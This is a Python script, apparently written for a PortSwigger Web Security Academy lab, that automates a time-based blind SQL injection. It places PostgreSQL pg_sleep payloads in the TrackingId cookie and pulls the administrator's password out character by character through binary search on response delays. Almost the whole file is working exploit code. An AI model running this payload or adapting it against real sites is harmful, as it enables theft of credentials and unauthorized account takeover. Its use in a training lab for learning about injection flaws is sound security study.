import requests
import math
import time

# manually add the following details
session_id = ""    
tracking_id = ""
url_id = ""
request_count = 0
# Target URL
url = "https://"+url_id+".web-security-academy.net/filter?category=Lifestyle"



headers = {
    # "Host": ".web-security-academy.net",
    # "Cookie": "TrackingId=b6XhgfujgITxoALKz; session=",
    "Sec-Ch-Ua": "\"Chromium\";v=\"141\", \"Not?A_Brand\";v=\"8\"",
    "Sec-Ch-Ua-Mobile": "?0",
    "Sec-Ch-Ua-Platform": "\"Linux\"",
    "Accept-Language": "en-US,en;q=0.9",
    "Upgrade-Insecure-Requests": "1",
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
    "Sec-Fetch-Site": "same-origin",
    "Sec-Fetch-Mode": "navigate",
    "Sec-Fetch-User": "?1",
    "Sec-Fetch-Dest": "document",
    "Referer": "https://+"+url_id+".web-security-academy.net/",
    "Accept-Encoding": "gzip, deflate, br",
    "Priority": "u=0, i"
}

## checks whether the character is number or cap_alpha or small_alpa
def check_char_type(target_index):
    global headers,session_id,tracking_id,url,request_count
    # >96 ==> small_alpha
    headers["Cookie"] = "TrackingId="+tracking_id+"'%3Bselect case when ascii(substr(password,"+str(target_index)+",1))>96 then pg_sleep(6)  end from users where username='administrator'--; session="+session_id
    start = math.ceil(time.time())
    r = requests.get(url,headers=headers,timeout=8)
    print(f"[INFO] Response status : {r.status_code}")
    end = math.ceil(time.time())
    delay = end-start

    request_count=request_count+1
    if(delay >5):
        print("[+] small_alpha")
        return 97,122;

    # >64 ==> cap_alpha
    headers["Cookie"] = "TrackingId="+tracking_id+"'%3Bselect case when ascii(substr(password,"+str(target_index)+",1))>64 then pg_sleep(6)  end from users where username='administrator'--; session="+session_id
    start = math.ceil(time.time())
    r = requests.get(url,headers=headers,timeout=8)
    print(f"[INFO] Response status : {r.status_code}")
    end = math.ceil(time.time())
    delay = end-start
    request_count=request_count+1
    if(delay >5):
        print("[+] cap_alpha")
        return 65,90;
    else :
        print("[+] numeric")
        return 48,57;


    # 
# FIND the length of the password with your own sql payload ---> 

password = ""
pass_len =  20

#for every index of 20 letter of password

for target_index in range(1,21):
    print(f"[INFO] Checking for index : {target_index}")
    low,high = check_char_type(target_index)
    mid = 0
    #loop for binary search for single target_index
    while low <= high:
        mid = math.ceil((low+high)/2)
        print(f"[INFO] low : {low} high : {high} mid = {mid}")
        #set comparer = =mid
        print(f"[INFO] checking '=' on ascii value of {mid}")
        headers["Cookie"] = "TrackingId="+tracking_id+"'%3Bselect case when ascii(substr(password,"+str(target_index)+",1))='"+str(mid)+"' then pg_sleep(6)  end from users where username='administrator'--; session="+session_id
        start = math.ceil(time.time())
        r = requests.get(url,headers=headers,timeout=8)
        print(f"[INFO]Response status : {r.status_code}")
        end = math.ceil(time.time())
        delay = end-start
        request_count=request_count+1
        if(delay >5):
            print(f"[!!!] FOUND at ascii value {mid} for {target_index}")
            password= password + chr(int(mid))
            break;

        else :
            #set comparer = < mid
            headers["Cookie"] = "TrackingId="+tracking_id+"'%3Bselect case when ascii(substr(password,"+str(target_index)+",1))<'"+str(mid)+"' then pg_sleep(6)  end from users where username='administrator'--; session="+session_id
            start = math.ceil(time.time())
            r = requests.get(url,headers=headers,timeout=8)
            print(f"[INFO] Response status : {r.status_code}")
            end = math.ceil(time.time())
            delay = end-start
            request_count=request_count+1
            if(delay >5):
                high = mid-1

            else :
                low = mid+1

print(password)
print(request_count)
